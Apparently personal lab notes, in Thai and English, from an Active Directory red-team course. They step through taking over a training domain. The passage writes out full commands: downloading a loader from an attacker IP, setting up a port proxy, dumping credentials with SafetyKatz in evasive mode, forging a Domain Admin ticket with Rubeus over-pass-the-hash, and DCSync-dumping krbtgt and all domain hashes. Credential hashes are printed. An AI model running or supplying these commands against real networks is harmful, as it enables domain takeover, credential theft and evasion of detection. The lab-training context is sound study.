**Identify a machine in the target domain where a Domain Admin session is available.** 
![[Pasted image 20260824102144.png]]
![[Pasted image 20260824102150.png]]
![[Pasted image 20260824102207.png]]
ดูเหมือนว่าเราต้อง Compromise MGMT ให้ได้ก่อน

**• Compromise the machine and escalate privileges to Domain Admin by abusing reverse shell on dcorp-ci.**

```powershell
winrs -r:dcorp-mgmt cmd /c "set username"
```
![[Pasted image 20260824104726.png]]
เรามีสิทธิ์ remote ไปที่ mgmt

โหลด Loader ไปไว้ที่ ci-admin
```powershell
iwr http://172.16.100.68/Loader.exe -OutFile C:\Users\Public\Loader.exe #ci-admin
```

ก็อปไปวางที่ mgmt ต่อ
```powershell
echo F | xcopy C:\Users\Public\Loader.exe \\dcorp-mgmt\C$\Users\Public\Loader.exe
```
	- xcopy ต้องการคำตอบเราเลยต้องใช้ echo F แล้วส่งค่าเข้าไปให้มัน

ทำ Port-Proxy
```powershell
$null | winrs -r:dcorp-mgmt "netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=172.16.100.68"
```

สั่งให้ Loader.exe มาเอาของทื่ studentVM(ผูกพอร์ตไว้) และสั่งให้ dump ทันที
```powershell
$null | winrs -r:dcorp-mgmt "cmd /c C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe sekurlsa::evasive-keys exit"
```

เราก็ได้ hash ของ svcadmin มาเราจะเอาไปทำ Over Pass The Hash ต่อเพราะ svcadmin คือ DA
![[Pasted image 20260824125835.png]]

```powershell
aes256:6366243a657a4ea04e406f1abc27f1ada358ccd0138ec5ca2835067719dc7011 #svcadmin
```

run as administrator (john) แล้วรันคำสั่งด้านล่าง
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args asktgt /user:svcadmin /aes256:6366243a657a4ea04e406f1abc27f1ada358ccd0138ec5ca2835067719dc7011 /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```
```
asktgt          = ขอ TGT จาก KDC
/user:svcadmin  = ในนามของ svcadmin
/aes256:6366... = ใช้ hash นี้แทน password
/domain:...     = บอกว่า Domain คือที่ไหน
/dc:dcorp-dc... = บอกว่า KDC อยู่ที่ไหน
/opsec          = ทำให้ดูเหมือน login ปกติ
/createnetonly  = สร้าง process ใหม่แบบพิเศษ
/show           = แสดง process ที่สร้าง
/ptt            = inject ticket เข้า process นั้น
```

เช็คที่ cmd ใหม่ที่ Rubeus สร้างขึึ้นมา
```powershell
winrs -r:dcorp-dc cmd /c "set username && set computername"
```
![[Pasted image 20260824134647.png]]
เรามีตั๋วของ DA แล้ว

Dump แค่ krbtgt
```Powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-dcsync /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /user:dcorp\krbtgt" "exit"
```

```powershell
krbtgt AES256: 154cb6624b1d859f7080a6615adc488f09f92843879b3d914cbcb5a8c3cda848
krbtgt NTLM: 4e9815869d2090ccfca61c1fe0d23986
```

Dump ทั้งหมดเลย
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\SafetyKatz.exe -args "lsadump::evasive-dcsync /domain:dollarcorp.moneycorp.local /dc:dcorp-dc.dollarcorp.moneycorp.local /all /csv" "exit"
```
![[Pasted image 20260824230621.png]]



เป็นที่มาของ [[Flag 11-17]]

**• Escalate privilege to DA by abusing derivative local admin through dcorp-adminsrv.On dcorp-adminsrv, tackle application allowlisting using:** 
	**– Gaps in Applocker rules.** 
	**– Disable Applocker by modifying GPO applicable to dcorp-adminsrv**


